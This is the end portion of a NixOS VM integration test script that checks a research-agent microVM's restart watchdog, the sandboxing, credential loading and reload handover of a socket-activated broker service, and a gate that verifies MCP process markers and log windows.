    assert "failed to start" in j and "released every slot and the marker" in j, j
    assert "reset-failed" not in j, f"the roll must not retry a failed start: {j}"
    assert boots("research-agent") == n_boots, "the roll started a failed VM again"

    def zero_watchdog_budget():
        workstation.succeed(
            "echo 0 > /run/research-agent-healthcheck/last-restart-epoch",
            "echo 0 > /run/research-agent-healthcheck/restart-burst-count",
        )

    def watchdog_journal():
        workstation.succeed("systemctl start research-agent-healthcheck.service")
        inv = workstation.succeed("systemctl show -P InvocationID research-agent-healthcheck.service").strip()
        return workstation.succeed(f"journalctl _SYSTEMD_INVOCATION_ID={inv} -o cat")

    # From here the watchdog's: no roll running, so its `failed` arm
    # restarts the VM.
    zero_watchdog_budget()
    hj = watchdog_journal()
    assert "unit is failed; restarting" in hj, f"after the roll gave up the watchdog must restart the VM: {hj!r}"
    workstation.wait_until_succeeds(f"test $(cat /run/fake-vm/boots | wc -l) -eq {n_boots + 1}", timeout=30)

    workstation.succeed(
        "rm /run/systemd/system/microvm@research-agent.service.d/zz-norestart.conf",
        "systemctl daemon-reload",
        "systemctl reset-failed research-vm-roll@research-agent.service",
    )
    workstation.succeed("rm /run/fake-vm/broken", "systemctl restart microvm@research-agent.service")
    workstation.wait_until_succeeds("ssh-keyscan -t ed25519 -p 2223 127.0.0.1 | grep -q ed25519")
    wait_state("research-vm-roll@research-agent.service", "inactive", 120)
    workstation.succeed("test ! -e /run/research-agent/rolling")
    assert slot_free(0) and slot_free(1)

    # ---------------------------------------------------------------
    # research-broker on the host, at runtime, with the stub server.py
    # (see `stubBroker`) in this node's research-agent source. The unit,
    # its sockets, its sandbox and the reload wiring are what is tested.
    # ---------------------------------------------------------------
    # Present because the source ships broker/server.py: the sockets are
    # up from boot, and nothing watches a checkout any more.
    for unit in ("research-broker.socket", "research-broker-admin.socket"):
        wait_state(unit, "active", 60)
    for unit in ("research-broker-code.path", "research-broker-code.service"):
        lf = workstation.succeed(f"systemctl show -P LoadState {unit}").strip()
        assert lf == "not-found", f"{unit}: the switch owns the code lifecycle now, got {lf}"
    unit_text = workstation.succeed("systemctl cat research-broker.service")
    assert "ConditionPathExists" not in unit_text, unit_text
    # A bump changes ROOT, so the switch reloads the unit, never restarts it.
    assert "X-ReloadIfChanged=true" in unit_text, unit_text
    # The reload contract (§12.2): ROOT is the source this generation was
    # built with; LINK is the /etc path the activation re-points to it.
    env = workstation.succeed("systemctl show -P Environment research-broker.service")
    m_root = re.search(r"RESEARCH_BROKER_CODE_ROOT=(\S+)", env)
    m_link = re.search(r"RESEARCH_BROKER_CODE_LINK=(\S+)", env)
    assert m_root and m_link, env
    code_root, code_link = m_root.group(1), m_link.group(1)
    assert code_link == "/etc/research-broker/code", code_link
    assert code_root == pinned, f"RESEARCH_BROKER_CODE_ROOT {code_root!r} != the pinned source {pinned!r}"
    assert workstation.succeed(f"realpath {code_link}").strip() == code_root
    binds = workstation.succeed("systemctl show -P BindReadOnlyPaths research-broker.service")
    for d in ("broker", "scraper"):
        assert f"{pinned}/{d}:/run/rb/{d}" in binds, binds

    # No secret decrypts in a test VM (no host key): plant fake values at
    # the exact paths the unit loads, taken from its own LoadCredential.
    # Before the first connection, which is what starts the service.
    assert unit_state("research-broker.service") == "inactive"
    creds = workstation.succeed(
        "systemctl cat research-broker.service | sed -n 's/^LoadCredential=//p'"
    ).split()
    broker_creds = [c.split(":", 1) for c in creds]
    assert len(broker_creds) == 8, f"LoadCredential: {creds}"
    for name, path in broker_creds:
        workstation.succeed(
            f"d=$(readlink -m $(dirname {path})) && mkdir -p \"$d\" && "
            f"printf 'FAKE-%s' {name} > \"$d/$(basename {path})\" && chmod 0400 \"$d/$(basename {path})\""
        )

    # The VM listener is host loopback :8124 and nothing else.
    listen = workstation.succeed("ss -ltnH 'sport = :8124' | awk '{print $4}'").split()
    assert listen == ["127.0.0.1:8124"], f"broker must listen on exactly 127.0.0.1:8124, got {listen}"
    perms = workstation.succeed("stat -c '%a %U' /run/research-broker/admin.sock").strip()
    assert perms == "600 jonathan", f"admin socket must be 0600 jonathan, got {perms!r}"

    # Socket activation over TCP, as the research VM would trigger it.
    out = workstation.succeed("${pkgs.curl}/bin/curl -sS -m 30 http://127.0.0.1:8124/v1/health")
    assert out == "ok", f"broker health via 127.0.0.1:8124: {out!r}"
    assert unit_state("research-broker.service") == "active"
    vm_probe = json.loads(workstation.succeed("${pkgs.curl}/bin/curl -sS -m 30 http://127.0.0.1:8124/probe"))
    assert vm_probe["listener"] == "vm", vm_probe
    # The VM listener does not serve the admin route.
    workstation.fail("${pkgs.curl}/bin/curl -sSf -m 10 http://127.0.0.1:8124/admin/health")

    # Admin socket: jonathan (the MCP server) gets in, another user does not.
    workstation.fail(
        "runuser -u nobody -- ${pkgs.curl}/bin/curl -sS -m 5 "
        "--unix-socket /run/research-broker/admin.sock http://admin/v1/health"
    )
    # Stands in for the scraper VM's hostfwd on host loopback :8123.
    workstation.succeed("systemctl stop microvm@scraper.service")
    workstation.succeed(
        "systemd-run --unit=fake-scraper-hostfwd ${pkgs.python3}/bin/python3 "
        "-m http.server 8123 --bind 127.0.0.1 --directory /var/empty"
    )
    workstation.wait_for_open_port(8123)
    up = "http://upstream:443/"
    probe = json.loads(workstation.succeed(as_jonathan(
        "${pkgs.curl}/bin/curl -sS -m 60 --unix-socket /run/research-broker/admin.sock "
        f"'http://admin/probe?up={up}'"
    )))
    print(f"[diag] broker sandbox probe: {probe}")
    assert probe["listener"] == "admin", probe
    assert sorted(probe["fdnames"].split(":")) == ["admin", "vm"], probe["fdnames"]
    # DynamicUser: a transient uid, neither root nor jonathan.
    assert 61184 <= probe["uid"] <= 65519, f"not a DynamicUser uid: {probe['uid']}"
    # Exactly the eight keyed-API credentials, readable, and none in env.
    assert sorted(probe["creds"]) == sorted([
        "exa-api-key", "tavily-api-key", "euipo-client-id", "euipo-client-secret",
        "ebay-client-id", "ebay-client-secret", "tradera-app-id", "tradera-app-key",
    ]), f"credentials: {sorted(probe['creds'])}"
    assert probe["creds"] == {n: f"FAKE-{n}" for n, _ in broker_creds}, probe["creds"]
    assert probe["env_has_fake"] is False, "a key reached the broker's environment"
    # Sees only its two code dirs of the source, read-only; no /home.
    assert probe["home"] == ["ok", []], f"/home must be an empty tmpfs: {probe['home']}"
    assert probe["write_code"][0] == "err", f"code dir must be read-only: {probe['write_code']}"
    assert probe["scraper_code"] == ["ok", True], probe["scraper_code"]
    # Still reaches what the real broker needs.
    assert probe["scraper_token"] == ["ok", True], f"scraper bearer unreadable: {probe['scraper_token']}"
    assert probe["loopback_scraper"] == ["ok", 200], f"host :8123 unreachable: {probe['loopback_scraper']}"
    assert probe["upstream"] == ["ok", 200], f"curl_cffi upstream call failed: {probe['upstream']}"
    # Its run-registry handover dir (§12.2): private to the dynamic user.
    assert probe["state_mode"] == "0o700", probe["state_mode"]

    # Hardening, scored by systemd itself; a regression fails the lane.
    sec = workstation.succeed("systemd-analyze security --no-pager research-broker.service")
    m = re.search(r"Overall exposure level for research-broker\.service: ([0-9.]+)", sec)
    assert m, sec
    print(f"[diag] research-broker exposure: {m.group(1)}")
    assert float(m.group(1)) <= 2.5, f"research-broker exposure {m.group(1)} > 2.5:\n{sec}"

    # --- Reload: a no-op while the link names the source the process was
    # started with; a handover once it names another (what a bump's
    # activation does before the switch reloads the unit).
    def starts():
        return workstation.succeed(
            "cat /var/lib/research-broker/starts"
        ).split()

    def reloads():
        return workstation.succeed(
            "cat /var/lib/research-broker/reloads 2>/dev/null || true"
        ).split("\n")[:-1]

    def admin_root():
        return json.loads(workstation.succeed(as_jonathan(
            "${pkgs.curl}/bin/curl -sS -m 30 --unix-socket /run/research-broker/admin.sock http://admin/admin/health"
        )))["code_root"]

    assert starts() == [code_root], starts()
    assert reloads() == [], reloads()
    assert admin_root() == code_root
    pid = workstation.succeed("systemctl show -P MainPID research-broker.service").strip()
    workstation.succeed("systemctl reload research-broker.service")
    workstation.wait_until_succeeds("grep -q '^noop ' /var/lib/research-broker/reloads", timeout=60)
    assert unit_state("research-broker.service") == "active"
    assert workstation.succeed("systemctl show -P MainPID research-broker.service").strip() == pid
    assert starts() == [code_root], f"broker restarted although its source did not move: {starts()}"
    # The link moved (here by hand, to a tree that is not the source):
    # SIGHUP hands over, exit 0, and the next connection re-activates it.
    workstation.succeed("ln -sfn /var/empty /etc/research-broker/code")
    workstation.succeed("systemctl reload research-broker.service")
    wait_state("research-broker.service", "inactive", 60)
    result = workstation.succeed("systemctl show -P Result research-broker.service").strip()
    assert result == "success", f"a handover must not count as a failure: {result}"
    assert reloads()[-1] == "exit /var/empty", reloads()
    workstation.succeed("ln -sfn /etc/static/research-broker/code /etc/research-broker/code")
    assert admin_root() == code_root
    assert starts() == [code_root, code_root], starts()

    # ---------------------------------------------------------------
    # research-mcp-protocheck (gate G3, §12.6): every live MCP python
    # process carries a protocol marker holding its own start tick, and
    # server.log shows no legacy dial inside the window.
    # ---------------------------------------------------------------
    UID = workstation.succeed("id -u jonathan").strip()
    RUN = f"/run/user/{UID}"
    MARKS = f"{RUN}/research-agent-mcp"
    # research-agent's default (no RESEARCH_AGENT_LOG, no XDG_STATE_HOME),
    # which G3 reads by default too. No MCP runs here to create it.
    LOG = "/home/jonathan/.local/state/research-agent/server.log"
    workstation.succeed(as_jonathan("mkdir -p /home/jonathan/.local/state/research-agent"))
    def protocheck(args=""):
        return workstation.execute(as_jonathan(
            f"env XDG_RUNTIME_DIR={RUN} research-mcp-protocheck {args}"
        ))
    def mark(pid, content):
        workstation.succeed(
            f"printf %s {shlex.quote(content)} > /tmp/marker",
            as_jonathan(f"mkdir -p {MARKS}"),
            f"install -o jonathan -g users -m 0600 /tmp/marker {MARKS}/{pid}",
        )
    # research-agent stamps server.log in UTC, with the Z.
    old_ts = workstation.succeed("date -u -d '-2 days' +%Y-%m-%dT%H:%M:%S").strip()
    new_ts = workstation.succeed("date -u -d '-1 hour' +%Y-%m-%dT%H:%M:%S").strip()
    workstation.succeed(as_jonathan(
        f"sh -c 'printf \"%s.000Z INFO pid=1 research-agent dial mode=broker era=legacy-ok\\n\" {old_ts} > {LOG}'"
    ))
    workstation.wait_until_succeeds(f"test -d {RUN}")
    # Check 3, the scraper runs current code, reads both of its runners'
    # workspace source as jonathan. The scraper VM is stopped here (its
    # :8123 is a stand-in, above), so no booted runner names a source: G3
    # refuses. Then `booted` -> `current`, as its start would link it.
    rc, out = protocheck()
    assert rc == 1 and "FAIL scraper: cannot prove it runs current code" in out, \
        f"a scraper with no readable booted runner must fail the gate: {out}"
    workstation.succeed("ln -sfn $(readlink /var/lib/microvms/scraper/current) /var/lib/microvms/scraper/booted")
    rc, out = protocheck()
    assert rc == 0, f"no MCP process, clean log: gate must pass: {out}"
    assert f"ok   scraper runs current code {pinned}" in out, f"G3 must report the scraper's code: {out}"
    # Check 4: the research VM (running since its restart above) mounts
    # the pinned source too.
    assert f"ok   research VM runs current code {pinned}" in out, f"G3 must report the research VM's code: {out}"
    assert f"({LOG} and its rotations reach back to {old_ts}Z)" in out, f"G3 must read the default log: {out}"
    # Zero is a legitimate count, but it must be VISIBLE: a run that
    # inspected nothing must not read like one that inspected everything.
    assert "examined 0 MCP process(es)" in out, f"the gate must state how many MCP processes it examined: {out}"
    # Any other user (here root, pointed at the real log) scans an empty
    # marker dir and its own processes only: refused, never a PASS.
    rc, out = workstation.execute(
        f"env XDG_RUNTIME_DIR={RUN} RESEARCH_AGENT_LOG={LOG} research-mcp-protocheck"
    )
    assert rc != 0 and "G3 PASS" not in out and "must run as jonathan" in out, \
        f"G3 run as root must refuse, not pass over nothing: rc={rc} {out}"
    # A pre-pull MCP process (no marker) holds the gate shut. Labelled with
    # its log as research-agent-mcp's wrapper labels it (`-X
    # research_agent_log=`, G3's log here), so only the marker decides.
    workstation.succeed(
        "systemd-run --uid=jonathan --unit=old-mcp ${pkgs.python3}/bin/python3 "
        f"-X research_agent_log={LOG} -c "
        "'import time; time.sleep(3600)' /nix/store/x-research-agent-mcp-bootstrap.py"
    )
    workstation.wait_until_succeeds("systemctl show -P MainPID old-mcp.service | grep -qv '^0$'")
    pid = workstation.succeed("systemctl show -P MainPID old-mcp.service").strip()
    rc, out = protocheck()
    assert rc != 0 and pid in out, f"unmarked MCP pid {pid} must fail the gate: rc={rc} {out}"
    assert "examined 1 MCP process(es)" in out, f"the gate must count the process it failed: {out}"
    # The marker holds its writer's own start tick (field 22 of
    # /proc/<pid>/stat, research-agent mcp_marker.py). Live only on an
    # exact match; everything else fails closed, and a fresh mtime proves
    # nothing.
    ticks = int(workstation.succeed(f"cat /proc/{pid}/stat").rsplit(")", 1)[1].split()[19])
    for content, why in ((str(ticks - 1), "start tick of another process (reused PID)"),
                         ("garbage", "malformed"),
                         ("", "empty")):
        mark(pid, content)
        rc, out = protocheck()
        print(f"[diag] protocheck, marker {why}: rc={rc} {out.strip()}")
        assert rc != 0 and pid in out, f"marker ({why}) must not pass pid {pid}: rc={rc} {out}"
    mark(pid, f"{ticks}\n")
    workstation.succeed(f"chmod 0000 {MARKS}/{pid}")
    rc, out = protocheck()
    print(f"[diag] protocheck, marker unreadable: rc={rc} {out.strip()}")
    assert rc != 0 and pid in out, f"an unreadable marker must fail closed: rc={rc} {out}"
    workstation.succeed(f"chmod 0600 {MARKS}/{pid}")
    # Exact match, even with an mtime older than the process: passes.
    workstation.succeed(f"touch -d '-1 day' {MARKS}/{pid}")
    rc, out = protocheck()
    print(f"[diag] protocheck, matching marker: rc={rc} {out.strip()}")
    assert rc == 0, f"marked MCP process: gate must pass: {out}"
    # A legacy dial inside the window holds it shut; outside it does not.
    workstation.succeed(as_jonathan(
        f"sh -c 'printf \"%s.000Z INFO pid=2 research-agent dial mode=legacy reason=no-broker era=legacy-ok\\n\" {new_ts} >> {LOG}'"
    ))
    rc, out = protocheck()
    assert rc != 0 and "mode=legacy" in out, f"legacy dial in window must fail: {out}"
    rc, out = protocheck("--window-hours 0.5")
    assert rc == 0, f"legacy dial outside a 30 min window must pass: {out}"
    # A log that does not reach back over the whole window proves nothing.
    workstation.succeed(as_jonathan(
        f"sh -c 'printf \"%s.000Z INFO pid=1 research-agent dial mode=broker\\n\" {new_ts} > {LOG}'"
    ))
    rc, out = protocheck()
    assert rc != 0, f"a log shorter than the window must fail the gate: {out}"
    workstation.succeed("systemctl stop old-mcp.service")
  '';
}
